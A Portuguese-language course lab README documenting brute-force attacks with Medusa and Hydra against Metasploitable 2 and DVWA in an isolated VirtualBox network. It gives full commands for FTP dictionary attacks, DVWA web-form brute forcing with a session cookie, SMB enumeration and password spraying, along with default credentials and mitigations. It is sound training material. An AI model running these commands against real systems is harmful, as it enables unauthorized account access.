# 🔐 Ataques de Força Bruta com Medusa e Kali Linux

> Projeto prático do desafio de **Cybersegurança da [DIO](https://www.dio.me/)** — implementação, documentação e análise de ataques de força bruta em ambiente controlado, usando **Kali Linux** e a ferramenta **Medusa** contra os alvos vulneráveis **Metasploitable 2** e **DVWA**.

![Kali](https://img.shields.io/badge/Kali%20Linux-557C94?logo=kalilinux&logoColor=white)
![Medusa](https://img.shields.io/badge/Medusa-Brute%20Force-red)
![VirtualBox](https://img.shields.io/badge/VirtualBox-Lab-183A61?logo=virtualbox&logoColor=white)
![Status](https://img.shields.io/badge/ambiente-controlado-green)

---

## ⚠️ Aviso Legal e Ético

> Todas as atividades deste repositório foram executadas em um **laboratório isolado**, montado em rede *host-only* dentro do VirtualBox, com máquinas **propositalmente vulneráveis** (Metasploitable 2 e DVWA) criadas para fins de estudo.
>
> **Testar força bruta, enumeração ou qualquer técnica ofensiva contra sistemas sem autorização expressa e por escrito é crime** (no Brasil, Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e Lei nº 14.155/2021). O conteúdo aqui tem finalidade **exclusivamente educacional**. Use apenas em ambientes que você controla ou para os quais tem permissão formal.

---

## 📑 Índice

1. [Objetivos](#-objetivos-de-aprendizagem)
2. [O que é força bruta](#-conceito-ataque-de-força-bruta)
3. [A ferramenta Medusa](#-a-ferramenta-medusa)
4. [Arquitetura do laboratório](#-arquitetura-do-laboratório)
5. [Configuração do ambiente](#-configuração-do-ambiente)
6. [Reconhecimento com Nmap](#-etapa-0--reconhecimento-com-nmap)
7. [Cenário 1 — Força bruta em FTP](#-cenário-1--força-bruta-em-ftp)
8. [Cenário 2 — Força bruta no formulário web (DVWA)](#-cenário-2--força-bruta-no-formulário-web-dvwa)
9. [Cenário 3 — Password spraying em SMB](#-cenário-3--password-spraying-em-smb)
10. [Wordlists](#-wordlists)
11. [Validação dos acessos](#-validação-dos-acessos)
12. [Medidas de mitigação](#-medidas-de-mitigação)
13. [Conclusão e aprendizados](#-conclusão-e-aprendizados)
14. [Referências](#-referências)

---

## 🎯 Objetivos de Aprendizagem

- Compreender ataques de força bruta em diferentes serviços (**FTP, Web e SMB**);
- Utilizar **Kali Linux** e **Medusa** para auditoria de segurança em ambiente controlado;
- Documentar processos técnicos de forma clara e estruturada;
- Reconhecer vulnerabilidades comuns e propor **medidas de mitigação**;
- Usar o **GitHub** como portfólio técnico.

---

## 💡 Conceito: Ataque de Força Bruta

Um **ataque de força bruta** é a tentativa de descobrir uma credencial (senha, chave, token) testando sistematicamente várias combinações até encontrar a correta. As variações mais comuns:

| Técnica | Descrição | Quando usar |
|---|---|---|
| **Força bruta pura** | Testa todas as combinações possíveis de caracteres | Senhas curtas; inviável para senhas longas |
| **Ataque de dicionário** | Testa senhas de uma lista pré-definida (*wordlist*) | Senhas fracas/comuns — o mais usado na prática |
| **Password spraying** | Testa **poucas** senhas contra **muitos** usuários | Evita bloqueio por tentativas; contorna lockout |
| **Credential stuffing** | Reutiliza pares usuário:senha vazados em outros serviços | Explora reúso de senhas |

O sucesso desses ataques depende quase sempre de **senhas fracas, padrão ou reutilizadas** e da **ausência de controles** (rate limiting, bloqueio de conta, MFA).

---

## 🛠 A ferramenta Medusa

O **Medusa** é um brute-forcer de login paralelo, rápido e modular, já incluído no Kali Linux. Trabalha por **módulos**, um para cada protocolo/serviço.

Sintaxe geral:

```bash
medusa -h <alvo> -u <usuario> -p <senha> -M <modulo> [opções]
```

Principais parâmetros:

| Parâmetro | Função |
|---|---|
| `-h` / `-H` | Host alvo / arquivo com lista de hosts |
| `-u` / `-U` | Usuário único / arquivo com lista de usuários |
| `-p` / `-P` | Senha única / arquivo com lista de senhas (wordlist) |
| `-M` | Módulo a ser usado (`ftp`, `smbnt`, `ssh`, `web-form`, `http`...) |
| `-m` | Parâmetro específico do módulo |
| `-t` | Número de threads (logins simultâneos) |
| `-f` / `-F` | Para após o primeiro sucesso no host / em qualquer host |
| `-n` | Porta customizada |
| `-O` | Salva o log em arquivo |
| `-e ns` | Testa também senha vazia (`n`) e senha = usuário (`s`) |

Listar módulos disponíveis e ajuda de um módulo:

```bash
medusa -d                 # lista todos os módulos
medusa -M web-form -q     # mostra as opções do módulo web-form
```

---

## 🧱 Arquitetura do Laboratório

```
┌──────────────────────────────────────────────────────────┐
│                  VirtualBox (Host)                         │
│                                                            │
│   ┌──────────────────┐        ┌──────────────────────┐    │
│   │   Kali Linux      │        │   Metasploitable 2    │    │
│   │   (ATACANTE)      │        │   (ALVO + DVWA)       │    │
│   │                   │        │                       │    │
│   │ 192.168.122.130    │◄──────►│ 192.168.122.128        │    │
│   │                   │ rede   │                       │    │
│   │ Medusa, Nmap,     │ host-  │ FTP (21), SMB (139/   │    │
│   │ enum4linux        │ only   │ 445), HTTP (80/DVWA)  │    │
│   └──────────────────┘        └──────────────────────┘    │
│                                                            │
│              Rede host-only: 192.168.122.0/24               │
│              (SEM acesso à internet / rede real)           │
└──────────────────────────────────────────────────────────┘
```

> 💡 A rede **host-only** garante que o Metasploitable (que é cheio de falhas) **não fique exposto** na sua rede doméstica nem na internet. As VMs só enxergam uma à outra e o host.

| Máquina | Papel | Download |
|---|---|---|
| **Kali Linux** | Atacante / auditor | <https://www.kali.org/get-kali/> |
| **Metasploitable 2** | Alvo vulnerável (hospeda o DVWA) | <https://sourceforge.net/projects/metasploitable/> |

---

## ⚙️ Configuração do Ambiente

### 1. Rede host-only no VirtualBox

No VirtualBox: **Arquivo → Ferramentas → Gerenciador de Rede → Redes Somente-Hospedeiro → Criar**. Isso cria o adaptador `vboxnet0` (geralmente `192.168.122.0/24`).

Em **cada VM**: *Configurações → Rede → Adaptador 1 → Conectado a: **Rede somente hospedeiro (host-only)***.

### 2. Descobrir os IPs

No **Metasploitable 2** (login padrão: `msfadmin` / `msfadmin`):

```bash
ifconfig       # anote o IP, ex.: 192.168.122.128
```

No **Kali**:

```bash
ip a           # anote o IP, ex.: 192.168.122.130
```

### 3. Testar conectividade

```bash
ping -c 4 192.168.122.128
```

### 4. Criar a pasta de trabalho e registrar tudo

```bash
mkdir -p ~/desafio-dio && cd ~/desafio-dio
script -a laboratorio.log      # grava toda a sessão do terminal em um log
# ... (ao terminar, digite 'exit' para fechar o log)
```

---

## 🔍 Etapa 0 — Reconhecimento com Nmap

Antes de atacar, **mapeamos** os serviços expostos no alvo:

```bash
nmap -sV -p- 192.168.122.128 -oN images/nmap_full.txt
```

Varredura focada nos serviços deste desafio:

```bash
nmap -sV -p 21,80,139,445 192.168.122.128
```

Saída esperada (resumida):

```
PORT    STATE SERVICE     VERSION
21/tcp  open  ftp         vsftpd 2.3.4
80/tcp  open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp open  netbios-ssn Samba smbd 3.X - 4.X
445/tcp open  netbios-ssn Samba smbd 3.X - 4.X
```

> 📸 *Salve o print em `images/01-nmap.png`.*

---

## 🎯 Cenário 1 — Força bruta em FTP

O serviço **FTP (porta 21)** do Metasploitable usa o `vsftpd 2.3.4`. Vamos tentar descobrir credenciais válidas por ataque de dicionário.

### Comando

```bash
medusa -h 192.168.122.128 \
       -U wordlists/usuarios.txt \
       -P wordlists/senhas.txt \
       -M ftp \
       -t 4 -f \
       -O images/ftp_resultado.log
```

**O que cada parte faz:**
- `-U wordlists/usuarios.txt` → testa cada usuário da lista;
- `-P wordlists/senhas.txt` → testa cada senha da lista;
- `-M ftp` → módulo do protocolo FTP;
- `-t 4` → 4 tentativas em paralelo;
- `-f` → para assim que achar uma credencial válida no host;
- `-O` → salva o resultado em arquivo.

### Resultado esperado

```
ACCOUNT FOUND: [ftp] Host: 192.168.122.128 User: msfadmin Password: msfadmin [SUCCESS]
```

> 📸 *Salve o print em `images/02-ftp-medusa.png`.*

### Dica: senha vazia e usuário = senha

```bash
medusa -h 192.168.122.128 -U wordlists/usuarios.txt -e ns -M ftp
```

O `-e ns` testa automaticamente **senha em branco** (`n`) e **senha igual ao nome de usuário** (`s`) — falhas extremamente comuns.

---

## 🌐 Cenário 2 — Força bruta no formulário web (DVWA)

O **DVWA** (*Damn Vulnerable Web Application*) roda no Metasploitable em `http://192.168.122.128/dvwa`. Ele tem uma página dedicada de **Brute Force** que automatizaremos.

### Preparação

1. Acesse `http://192.168.122.128/dvwa` no navegador do Kali.
2. Login padrão do DVWA: **`admin` / `password`**.
3. Vá em **DVWA Security** e ajuste o nível para **`low`**.
4. Capture o **cookie de sessão**: pressione `F12 → Application/Storage → Cookies`. Anote o `PHPSESSID` e o `security=low`.

### Comando (módulo `web-form` do Medusa)

A página de brute force do DVWA usa o método **GET**. É preciso enviar o cookie da sessão autenticada:

```bash
medusa -h 192.168.122.128 \
       -u admin \
       -P wordlists/senhas.txt \
       -M web-form \
       -m FORM:"/dvwa/vulnerabilities/brute/" \
       -m FORM-DATA:"get?username=&password=&Login=Login" \
       -m DENY-SIGNAL:"Username and/or password incorrect" \
       -m "COOKIE:security=low; PHPSESSID=COLE_SEU_PHPSESSID_AQUI" \
       -t 2
```

**Pontos-chave:**
- `FORM` → o caminho (path) do formulário;
- `FORM-DATA` → método (`get`) e os campos do formulário;
- `DENY-SIGNAL` → o texto que aparece **quando o login falha** (é assim que o Medusa sabe diferenciar sucesso de erro);
- `COOKIE` → cookie da sessão já autenticada no DVWA.

### Resultado esperado

```
ACCOUNT FOUND: [web-form] Host: 192.168.122.128 User: admin Password: password [SUCCESS]
```

> 📸 *Salve o print em `images/03-dvwa-medusa.png`.*

### Alternativa com Hydra

Caso prefira comparar ferramentas, o mesmo ataque com **Hydra**:

```bash
hydra -l admin -P wordlists/senhas.txt 192.168.122.128 \
  http-get-form "/dvwa/vulnerabilities/brute/:username=^USER^&password=^PASS^&Login=Login:H=Cookie: security=low; PHPSESSID=COLE_AQUI:Username and/or password incorrect"
```

---

## 📡 Cenário 3 — Password spraying em SMB

No **password spraying**, invertemos a lógica: testamos **uma senha comum contra muitos usuários**. Isso reduz o risco de bloqueio de conta e é muito eficaz em ambientes corporativos.

### 3.1 Enumeração de usuários

Antes de pulverizar, precisamos saber **quais usuários existem**. Usamos o `enum4linux`:

```bash
enum4linux -U 192.168.122.128 | tee images/smb_usuarios.txt
```

Ou com Nmap:

```bash
nmap --script smb-enum-users.nse -p 445 192.168.122.128
```

Usuários típicos descobertos no Metasploitable: `msfadmin`, `user`, `service`, `postgres`, `klog`, `sys`, `root`, `games`, `nobody`...

> 📸 *Salve o print em `images/04-enum4linux.png`.*

### 3.2 O spraying com Medusa (módulo `smbnt`)

```bash
medusa -h 192.168.122.128 \
       -U wordlists/usuarios.txt \
       -p "msfadmin" \
       -M smbnt \
       -t 1 \
       -O images/smb_resultado.log
```

Repetindo com outra senha comum do laboratório:

```bash
medusa -h 192.168.122.128 -U wordlists/usuarios.txt -p "user" -M smbnt
```

### Resultado esperado

```
ACCOUNT FOUND: [smbnt] Host: 192.168.122.128 User: msfadmin Password: msfadmin [SUCCESS]
```

> 📸 *Salve o print em `images/05-smb-spraying.png`.*

---

## 📝 Wordlists

Este repositório traz wordlists **simples e didáticas** em [`/wordlists`](./wordlists):

- [`usuarios.txt`](./wordlists/usuarios.txt) — usuários comuns do Metasploitable 2;
- [`senhas.txt`](./wordlists/senhas.txt) — senhas fracas/padrão mais frequentes.

O Kali também traz wordlists prontas e muito maiores, úteis para comparação:

```bash
ls -lh /usr/share/wordlists/
zcat /usr/share/wordlists/rockyou.txt.gz | head -n 20   # a clássica rockyou (14 milhões de senhas)
```

Criar uma wordlist customizada é trivial:

```bash
# gerar combinações com crunch (ex.: 4 dígitos numéricos)
crunch 4 4 0123456789 -o wordlists/pins.txt
```

---

## ✅ Validação dos Acessos

Encontrar a senha é só metade do trabalho — é preciso **provar que o acesso funciona**.

**FTP:**
```bash
ftp 192.168.122.128
# Name: msfadmin / Password: msfadmin → login efetuado
```

**SMB:**
```bash
smbclient -L //192.168.122.128/ -U msfadmin
```

**DVWA:** fazer login no navegador com `admin:password` e confirmar a sessão.

> 📸 *Salve os prints de validação em `images/06-validacao-*.png`.*

---

## 🛡 Medidas de Mitigação

A grande lição do desafio: **todo ataque bem-sucedido aqui tem uma defesa correspondente.**

| Vulnerabilidade explorada | Mitigação recomendada |
|---|---|
| Senhas fracas / padrão | **Política de senhas fortes** (≥12 caracteres, maiúsc./minúsc./números/símbolos) e proibição de senhas padrão |
| Senhas reutilizadas | Gerenciador de senhas; senhas únicas por serviço |
| Tentativas ilimitadas | **Rate limiting** e **bloqueio de conta** após N tentativas (ex.: `fail2ban`) |
| Ausência de 2º fator | **Autenticação multifator (MFA/2FA)** |
| FTP em texto claro | Trocar FTP por **SFTP/FTPS**; desabilitar login anônimo |
| Serviços expostos desnecessariamente | **Segmentação de rede** e firewall; fechar portas não usadas |
| Enumeração de usuários | Mensagens de erro **genéricas** ("usuário ou senha inválidos"); restringir `null sessions` no SMB |
| Falta de monitoramento | **Logs e alertas** (SIEM) para detectar picos de tentativas de login |

### Exemplo prático: fail2ban

O `fail2ban` monitora os logs e **bane IPs** que erram o login repetidas vezes — uma defesa direta contra força bruta:

```bash
sudo apt install fail2ban
sudo systemctl enable --now fail2ban
# jail.local → maxretry = 3, bantime = 3600
```

---

## 📸 Evidências da Execução

Laboratório executado em **20/12/2026**, alvo **Metasploitable 2** em `192.168.122.128`.

### 0. Conectividade (rede host-only)
As VMs se enxergam — 0% de perda de pacotes.

![Ping](images/00-ping.png)

### 1. Reconhecimento com Nmap
Portas e serviços do alvo confirmados: FTP (vsftpd 2.3.4), HTTP (Apache 2.2.8) e Samba.

![Nmap](images/01-nmap.png)

### 2. Cenário FTP — Força bruta
Credencial `msfadmin:msfadmin` encontrada pelo Medusa:

![FTP Medusa](images/02-ftp-medusa.png)

**Validação do acesso** — login real no FTP e listagem do diretório remoto:

![FTP Validação](images/03-ftp-validacao.png)

### 3. Cenário SMB — Enumeração + Password spraying
Enumeração de usuários via `enum4linux`:

![enum4linux](images/04-enum4linux.png)

Password spraying com Medusa — `msfadmin:msfadmin` com acesso **ADMIN$**:

![SMB Spraying](images/05-smb-spraying.png)

### 4. Cenário Web (DVWA) — Força bruta em formulário
Cookie de sessão (`PHPSESSID` + `security=low`) obtido após login no DVWA:

![DVWA Cookie](images/06-dvwa-cookie.png)

Ataque ao formulário com o módulo `web-form` do Medusa — `admin:password` encontrada:

![DVWA Medusa](images/07-dvwa-medusa.png)

### 📊 Resumo dos resultados

| Cenário | Serviço | Porta | Credencial descoberta | Observação |
|---|---|---|---|---|
| FTP | vsftpd 2.3.4 | 21 | `msfadmin` / `msfadmin` | Login validado |
| SMB | Samba | 445 | `msfadmin` / `msfadmin` | Acesso ADMIN$ |
| Web | DVWA (nível low) | 80 | `admin` / `password` | Via módulo web-form |

> Todas as credenciais eram **padrão/fracas** e foram quebradas em **segundos** — a evidência prática do porquê senhas fortes, rate limiting e MFA são indispensáveis.

---

## 🎓 Conclusão e Aprendizados

Durante este desafio foi possível:

- Montar um **laboratório isolado** e seguro para práticas ofensivas;
- Entender na prática por que **senhas fracas e serviços mal configurados** são a porta de entrada mais comum em incidentes;
- Dominar o **Medusa** em três protocolos diferentes (FTP, Web e SMB), além de ferramentas de apoio (Nmap, enum4linux, Hydra);
- Perceber que **cada técnica ofensiva aponta diretamente para um controle defensivo** — o objetivo final da auditoria é **fortalecer** o ambiente;
- Documentar e versionar tudo no GitHub como portfólio técnico.

> 🔑 **Reflexão:** a força bruta não "quebra" a criptografia — ela explora o elo mais fraco, que quase sempre é o **fator humano** (senhas previsíveis) e a **falta de controles básicos**. Defesa em profundidade (senha forte + MFA + rate limiting + monitoramento) torna o ataque economicamente inviável.

---

## 📚 Referências

- [Kali Linux — Site Oficial](https://www.kali.org/)
- [Medusa — Documentação (foofus.net)](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA — Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 — Guia Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap — Manual Oficial](https://nmap.org/book/)
- [OWASP — Brute Force Attack](https://owasp.org/www-community/attacks/Brute_force_attack)
- [DIO — Digital Innovation One](https://www.dio.me/)

---

<div align="center">

Desenvolvido como parte da formação em **Cybersegurança** da **DIO** 🚀

*Uso exclusivamente educacional em ambiente controlado.*

</div>
